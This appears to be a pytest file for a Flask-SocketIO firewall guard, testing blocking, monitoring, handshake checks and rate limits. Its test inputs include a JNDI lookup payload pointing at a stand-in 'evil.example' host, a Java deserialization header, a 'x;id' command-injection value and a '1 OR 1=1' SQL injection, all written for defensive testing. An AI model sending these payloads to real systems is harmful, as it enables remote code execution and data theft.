"""Flask-SocketIO events through a real SocketIO server and its test client."""

import json
import logging

import pytest

flask_socketio = pytest.importorskip("flask_socketio")
from flask import Flask  # noqa: E402
from flask_socketio import SocketIO, emit  # noqa: E402

from aiwaf.flask.websocket import aiwaf_message, guard_socketio  # noqa: E402


def server(**guard):
    app = Flask(__name__)
    socketio = SocketIO(app)
    seen = []

    @socketio.on("chat")
    def chat(data):
        seen.append(data)
        emit("reply", {"got": data})

    @socketio.on("upload", namespace="/files")
    def upload(blob):
        seen.append(blob)

    if guard is not None:
        guard_socketio(socketio, **guard)
    return app, socketio, seen


def test_ordinary_events_reach_handlers_and_an_attack_disconnects(caplog):
    app, socketio, seen = server()
    client = socketio.test_client(app)
    client.emit("chat", {"text": "O'Reilly's guide"})
    assert client.get_received()[-1]["args"][0] == {"got": {"text": "O'Reilly's guide"}}
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        client.emit("chat", {"text": "${jndi:ldap://evil.example/a}"})
    assert seen == [{"text": "O'Reilly's guide"}]
    assert not client.is_connected()
    assert json.loads(caplog.records[0].getMessage()) == {"event": "aiwaf.websocket", "mode": "block", "path": "/",
                                                          "rule": "rce_jndi_lookup"}
    assert "evil.example" not in caplog.text


def test_binary_and_namespaced_events_are_checked():
    app, socketio, seen = server()
    client = socketio.test_client(app, namespace="/files")
    client.emit("upload", b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap", namespace="/files")
    assert seen == []
    assert not client.is_connected(namespace="/files")


def test_monitor_runs_the_handler_and_off_checks_nothing(caplog):
    app, socketio, seen = server(mode="monitor")
    client = socketio.test_client(app)
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        client.emit("chat", "x;id")
    assert seen == ["x;id"] and client.is_connected()
    assert json.loads(caplog.records[0].getMessage())["mode"] == "monitor"
    app, socketio, seen = server(mode="off")
    socketio.test_client(app).emit("chat", "x;id")
    assert seen == ["x;id"]


def test_the_decorator_checks_one_handler():
    app = Flask(__name__)
    socketio = SocketIO(app)
    seen = []

    @socketio.on("chat")
    @aiwaf_message()
    def chat(data):
        seen.append(data)

    @socketio.on("free")
    @aiwaf_message(mode="off")
    def free(data):
        seen.append(data)

    client = socketio.test_client(app)
    client.emit("chat", "hello")
    client.emit("free", "x;id")
    client.emit("chat", "1 OR 1=1")
    assert seen == ["hello", "x;id"]
    assert not client.is_connected()


def test_an_event_that_cant_be_read_is_refused_and_an_unknown_version_fails_loudly():
    app, socketio, seen = server()
    cyclic = {}
    cyclic["self"] = cyclic
    from aiwaf.flask.websocket import _event_finding
    from aiwaf.core.sql_injection import SQLInjectionPolicy

    assert _event_finding("chat", [cyclic], SQLInjectionPolicy()).status == 413

    class Unknown:
        pass

    with pytest.raises(RuntimeError):
        guard_socketio(Unknown())


def test_flask_socket_guards_inherit_app_profile_unless_overridden(monkeypatch, caplog):
    from aiwaf.core import profiles

    monkeypatch.delenv("AIWAF_SQL_INJECTION_MODE", raising=False)
    monkeypatch.delenv("AIWAF_PROFILE", raising=False)
    monkeypatch.setattr(profiles, "_active", None)

    app, socketio, seen = server()  # guard_socketio registered with mode=None
    app.config["AIWAF_PROFILE"] = "monitor"
    with app.app_context():
        client = socketio.test_client(app)
        with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
            client.emit("chat", "x;id")
        assert seen == ["x;id"] and client.is_connected()
        assert json.loads(caplog.records[-1].getMessage())["mode"] == "monitor"

    # Explicit AIWAF_SQL_INJECTION_MODE in app.config or env overrides AIWAF_PROFILE=monitor.
    app_blk, socketio_blk, seen_blk = server()
    app_blk.config["AIWAF_PROFILE"] = "monitor"
    app_blk.config["AIWAF_SQL_INJECTION_MODE"] = "block"
    with app_blk.app_context():
        c_blk = socketio_blk.test_client(app_blk)
        c_blk.emit("chat", "x;id")
        assert seen_blk == [] and not c_blk.is_connected()

    # Decorator @aiwaf_message() inherits AIWAF_PROFILE=monitor at runtime.
    dec_app = Flask(__name__)
    dec_socketio = SocketIO(dec_app)
    dec_seen = []

    @dec_socketio.on("chat")
    @aiwaf_message()
    def on_chat(data):
        dec_seen.append(data)

    monkeypatch.setenv("AIWAF_PROFILE", "monitor")
    with dec_app.app_context():
        c_dec = dec_socketio.test_client(dec_app)
        c_dec.emit("chat", "x;id")
        assert dec_seen == ["x;id"] and c_dec.is_connected()
        monkeypatch.setenv("AIWAF_SQL_INJECTION_MODE", "block")
        c_dec.emit("chat", "1 OR 1=1")
        assert dec_seen == ["x;id"] and not c_dec.is_connected()


def test_the_handshake_is_checked_before_the_connect_handler(caplog):
    app, socketio, _seen = server(allowed_origins="https://app.example.com", max_connections_per_ip=1,
                                  authorize=lambda request: request.args.get("token") != "bad")
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        foreign = socketio.test_client(app, headers={"Origin": "https://evil.example"})
        assert not foreign.is_connected()
        refused = socketio.test_client(app, query_string="token=bad")
        assert not refused.is_connected()
        first = socketio.test_client(app, headers={"Origin": "https://app.example.com"})
        assert first.is_connected()
        second = socketio.test_client(app)
        assert not second.is_connected()
        first.disconnect()
        third = socketio.test_client(app)
        assert third.is_connected()
    rules = [json.loads(record.getMessage())["rule"] for record in caplog.records]
    assert rules == ["websocket_origin", "websocket_unauthorized", "websocket_connection_limit"]


def test_a_monitored_handshake_is_logged_and_allowed(caplog):
    app, socketio, _seen = server(mode="monitor", allowed_origins=["https://app.example.com"])
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        client = socketio.test_client(app, headers={"Origin": "https://evil.example"})
    assert client.is_connected()
    assert json.loads(caplog.records[-1].getMessage())["rule"] == "websocket_origin"


def test_a_client_sending_events_too_fast_is_disconnected(caplog):
    app, socketio, seen = server(max_messages=2, message_window=60)
    client = socketio.test_client(app)
    other = socketio.test_client(app)
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        for n in range(3):
            client.emit("chat", n)
    assert seen == [0, 1]
    assert not client.is_connected()
    assert json.loads(caplog.records[-1].getMessage())["rule"] == "websocket_message_rate"
    # Each connection has its own count.
    other.emit("chat", "x")
    assert other.is_connected() and seen[-1] == "x"
